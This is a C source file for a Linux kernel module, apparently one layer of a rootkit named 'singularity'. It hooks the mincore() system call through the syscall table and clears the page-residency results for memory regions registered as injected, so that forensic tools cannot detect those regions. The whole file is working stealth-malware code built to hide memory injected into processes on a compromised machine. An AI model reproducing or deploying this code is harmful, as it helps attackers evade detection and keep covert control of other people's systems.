// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: mincore() Residency Filtering
 * 
 * CRITICAL LAYER - mincore() reveals page residency and can detect
 * injected memory regions. Complete zeroing of residency for injected
 * pages required.
 */

#include <linux/kernel.h>
#include <linux/mm.h>
#include <linux/uaccess.h>
#include <linux/slab.h>
#include <linux/sched.h>
#include <uapi/asm/unistd.h>
#include "singularity_core.h"

// ============================================================================
// mincore Residency Filtering
// ============================================================================

static sg_syscall_fn_t orig_mincore;

static asmlinkage long hooked_mincore(unsigned long a0, unsigned long a1,
				 unsigned long a2, unsigned long a3,
				 unsigned long a4, unsigned long a5)
{
	struct mc_range {
		unsigned long off;
		unsigned long len;
	};
	long rc;
	unsigned long start, len, end, nr_pages;
	unsigned char __user *vec;
	struct mc_range *ranges;
	size_t nr = 0, i;
	struct sg_entry *e;
	unsigned long irq_flags;

	if (!orig_mincore)
		return -ENOSYS;

	rc = orig_mincore(a0, a1, a2, a3, a4, a5);
	if (rc != 0 ||
	    !sg_gate_entry(current->tgid, current->tgid, HK_FLAG_MINCORE))
		return rc;

	start = (unsigned long)a0;
	len = (unsigned long)a1;
	vec = (unsigned char __user *)a2;
	nr_pages = (len + PAGE_SIZE - 1) >> PAGE_SHIFT;
	end = start + (nr_pages << PAGE_SHIFT);

	ranges = kmalloc_array(SG_MAX_ENTRIES, sizeof(*ranges), GFP_KERNEL);
	if (!ranges)
		return rc;

	/*
	 * g_entries_lock is held with IRQs off, so nothing here may sleep.
	 * The VMA cross-check that used to run here took mmap_sem inside the
	 * lock, which schedules in atomic context; the registry values are
	 * authoritative and a stale range only makes clear_user() fail.
	 */
	spin_lock_irqsave(&g_entries_lock, irq_flags);
	list_for_each_entry(e, &g_entries, list) {
		unsigned long ov_s, ov_e;

		if (e->pid != current->tgid ||
		    !(e->flags & HK_FLAG_MINCORE) || e->size == 0)
			continue;

		ov_s = max(start, e->base);
		ov_e = min(end, e->base + e->size);
		if (ov_s < ov_e && nr < SG_MAX_ENTRIES) {
			ranges[nr].off = (ov_s - start) >> PAGE_SHIFT;
			ranges[nr].len = ((ov_e - ov_s) + PAGE_SIZE - 1) >>
					 PAGE_SHIFT;
			nr++;
		}
	}
	spin_unlock_irqrestore(&g_entries_lock, irq_flags);

	for (i = 0; i < nr; i++) {
		if (ranges[i].off + ranges[i].len <= nr_pages) {
			if (clear_user(vec + ranges[i].off, ranges[i].len))
				;
		}
	}
	if (nr > 0)
		sg_forensic_log(current->pid, "mincore", "zeroed_residency", (int)nr);

	kfree(ranges);
	return rc;
}

int l6_mincore_install(void)
{
	if (!g_syms.sys_call_table)
		return -ENOENT;
#ifdef __NR_mincore
	return sg_install_hook("l6_mincore", SG_HOOK_SYSCALL,
			       (void *)(long)__NR_mincore, hooked_mincore,
			       (void **)&orig_mincore);
#else
	return -ENOSYS;
#endif
}

void l6_mincore_uninstall(void)
{
	sg_uninstall_hook("l6_mincore");
}